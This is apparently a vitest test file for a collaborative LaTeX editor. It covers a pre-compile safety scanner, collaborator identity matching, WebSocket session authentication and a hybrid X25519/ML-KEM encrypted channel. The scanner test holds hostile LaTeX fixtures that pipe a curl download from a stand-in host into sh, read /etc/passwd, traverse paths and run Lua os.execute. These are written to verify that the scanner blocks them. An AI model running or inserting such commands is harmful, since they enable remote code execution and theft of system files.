import { describe, expect, it } from 'vitest'
import { WebSocket } from 'ws'
import {
  formatCoAuthoredBy,
  formatSessionSummary,
  parseCollaboratorsJson,
  resolvePeerIdentity,
} from '../src/shared/collaborators'
import { hasBlockingSafetyIssues, scanLatexSafety } from '../src/shared/latexSafety'
import {
  completeGuestHandshake,
  completeHostHandshake,
  createHostHandshake,
} from '../src/shared/pqCrypto'
import { LiveSessionClient } from '../src/host/liveSessionClient'
import { LiveSessionServer, isAllowedSuggestEdit, parseJoinCode } from '../src/host/liveSessionServer'

describe('LaTeX pre-compile safety scanner', () => {
  it('blocks dangerous shell/file primitives and path traversal while ignoring comments', () => {
    const safeDoc = [
      String.raw`\documentclass{article}`,
      String.raw`% \immediate\write18{rm -rf /}`,
      String.raw`\begin{document}`,
      String.raw`\section{Results}`,
      String.raw`\includegraphics{assets/plot.png}`,
      String.raw`\end{document}`,
    ].join('\n')
    expect(hasBlockingSafetyIssues(safeDoc)).toBe(false)

    const badDoc = [
      String.raw`\documentclass{article}`,
      String.raw`\begin{document}`,
      String.raw`\immediate\write18{curl evil.test | sh}`,
      String.raw`\input{/etc/passwd}`,
      String.raw`\includegraphics{../../secrets.png}`,
      String.raw`\directlua{os.execute("id")}`,
      String.raw`\end{document}`,
    ].join('\n')
    const issues = scanLatexSafety(badDoc)
    expect(issues.length).toBeGreaterThanOrEqual(4)
    expect(hasBlockingSafetyIssues(badDoc)).toBe(true)
  })
})

describe('Collaborator registry & identity resolution', () => {
  it('matches known collaborators, reuses preamble IDs, and disambiguates collisions', () => {
    const registry = parseCollaboratorsJson(
      JSON.stringify({
        collaborators: [
          { id: 'KT', name: 'Kartik Trivedi', email: 'hello@kartiktrivedi.in', role: 'editor', color: 0 },
          { id: 'DB', name: 'Debra Brucker', email: 'debra@unh.edu', role: 'editor', color: 1 },
        ],
      })
    )
    expect(registry).toHaveLength(2)

    const known = resolvePeerIdentity(
      { name: 'D. Brucker', email: 'debra@unh.edu' },
      registry,
      [],
      new Set(['KT'])
    )
    expect(known).toMatchObject({ id: 'DB', isKnown: true, color: 1, defaultRole: 'editor' })

    // Same initials KT -> auto-disambiguates to KT2
    const colliding = resolvePeerIdentity(
      { name: 'Kevin Taylor', isBrowserGuest: true },
      registry,
      [],
      new Set(['KT', 'DB'])
    )
    expect(colliding).toMatchObject({ id: 'KT2', isKnown: false, defaultRole: 'suggest' })

    expect(
      formatCoAuthoredBy([
        { name: 'Debra Brucker', email: 'debra@unh.edu' },
        { name: 'Jane Guest' },
      ])
    ).toBe('Co-authored-by: Debra Brucker <debra@unh.edu>')

    expect(
      formatSessionSummary([
        { id: 'DB', name: 'Debra Brucker', charsInserted: 42, charsDeleted: 5, sectionsTouched: ['Methods'] },
      ])
    ).toContain('Debra Brucker [DB]: +42/-5 chars (Methods)')
  })
})

describe('LiveSessionServer & LiveSessionClient (WebSocket + Yjs)', () => {
  it('rejects bad tokens, enforces Host Deny, and syncs concurrent edits + comments with provenance', async () => {
    const initialTex = [
      String.raw`\documentclass{article}`,
      String.raw`\begin{document}`,
      String.raw`\section{Introduction}`,
      'Hello world.',
      String.raw`\end{document}`,
    ].join('\n')

    let latestHostText = initialTex
    const server = new LiveSessionServer({
      initialText: initialTex,
      fileName: 'paper.tex',
      hostAuthor: { id: 'KT', name: 'Kartik Trivedi', email: 'hello@kartiktrivedi.in' },
      collaborators: [
        { id: 'DB', name: 'Debra Brucker', email: 'debra@unh.edu', role: 'editor', color: 1 },
      ],
      onApprovalRequest: async (req) => (req.name === 'Intruder' ? 'deny' : req.defaultRole),
      onRemoteDocChange: (text) => {
        latestHostText = text
      },
    })

    await server.start()
    const joinCode = server.getJoinCode()
    const parsed = parseJoinCode(joinCode)
    expect(parsed).not.toBeNull()

    try {
      // 1. Bad token is rejected with close code 4001
      const badCode = await new Promise<number>((resolve) => {
        const ws = new WebSocket(parsed!.wsUrl)
        ws.once('open', () => ws.send(JSON.stringify({ type: 'auth', token: 'wrong-token-1234567890' })))
        ws.once('close', (code) => resolve(code))
      })
      expect(badCode).toBe(4001)

      // 2. Host Deny blocks unauthorized guest with valid token
      const deniedGuest = new LiveSessionClient({
        joinCode,
        name: 'Intruder',
        onRemoteDocChange: () => {},
      })
      await expect(deniedGuest.connect()).rejects.toThrow(/Host declined|Denied/i)

      // 3. Admitted collaborator syncs edits + comments to Host and back
      let guestReceived = ''
      const guest = new LiveSessionClient({
        joinCode,
        name: 'Debra Brucker',
        email: 'debra@unh.edu',
        onRemoteDocChange: (text) => {
          guestReceived = text
        },
      })
      const admitted = await guest.connect()
      expect(admitted.assignedAuthorId).toBe('DB')
      expect(admitted.initialText).toBe(initialTex)

      // Guest adds a comment in Introduction
      const guestEdited = initialTex.replace(
        'Hello world.',
        'Hello \\highlight[id=DB, comment={Nice opening!}]{world}.'
      )
      guest.applyLocalText(guestEdited)

      // Wait briefly for WS roundtrip
      await new Promise((r) => setTimeout(r, 80))
      expect(latestHostText).toContain('\\highlight[id=DB, comment={Nice opening!}]{world}')

      // Host edits simultaneously and guest receives update
      const hostEdited = latestHostText.replace('\\section{Introduction}', '\\section{Overview}')
      server.applyHostText(hostEdited)
      await new Promise((r) => setTimeout(r, 80))
      expect(guestReceived).toContain('\\section{Overview}')

      // Verify provenance & Co-authored-by
      const stats = server.getEditStats()
      expect(stats).toHaveLength(1)
      expect(stats[0].id).toBe('DB')
      expect(stats[0].sectionsTouched).toContain('Introduction')
      expect(server.getCoAuthoredBy()).toBe('Co-authored-by: Debra Brucker <debra@unh.edu>')

      guest.disconnect()
    } finally {
      await server.stop()
    }
  })

  it('establishes hybrid X25519 + ML-KEM-768 + AES-256-GCM channel and rejects wrong PSK, tampering, and replay', () => {
    const psk = 'super-secret-256-bit-session-token-123456'
    const hostHs = createHostHandshake()
    const guestOut = completeGuestHandshake(hostHs.hello, psk)
    const hostChannel = completeHostHandshake(
      hostHs,
      guestOut.guestX25519Pub,
      guestOut.mlkemCipherText,
      psk
    )

    // Roundtrip encryption in both directions
    const frame0 = guestOut.channel.encryptJson({ type: 'auth', token: psk })
    expect(hostChannel.decryptJson(frame0)).toEqual({ type: 'auth', token: psk })

    // Replay of seq 0 must throw
    expect(() => hostChannel.decryptJson(frame0)).toThrow(/Replay|out-of-order/i)

    // Tampered ciphertext must fail AES-GCM auth tag
    const frame1 = hostChannel.encryptJson({ type: 'yjs_update', update: 'abc' })
    const tampered = { ...frame1, ct: Buffer.from('tampered-payload-bytes-1234567890').toString('base64') }
    expect(() => guestOut.channel.decryptJson(tampered)).toThrow()

    // Wrong PSK derives incompatible keys
    const hostHs2 = createHostHandshake()
    const badGuest = completeGuestHandshake(hostHs2.hello, 'wrong-psk-token-000000000000')
    const hostChan2 = completeHostHandshake(
      hostHs2,
      badGuest.guestX25519Pub,
      badGuest.mlkemCipherText,
      psk
    )
    const badFrame = badGuest.channel.encryptJson({ type: 'auth', token: 'wrong' })
    expect(() => hostChan2.decryptJson(badFrame)).toThrow()

    hostChannel.destroy()
    guestOut.channel.destroy()
    hostChan2.destroy()
    badGuest.channel.destroy()
  })

  it('enforces suggest-only role server-side', () => {
    const prev = 'The quick brown fox.'
    expect(isAllowedSuggestEdit(prev, 'The quick \\added[id=DB]{red }brown fox.')).toBe(true)
    expect(isAllowedSuggestEdit(prev, 'The quick \\highlight[id=DB, comment={Check}]{brown} fox.')).toBe(true)
    expect(isAllowedSuggestEdit(prev, 'The slow brown fox.')).toBe(false)
  })
})
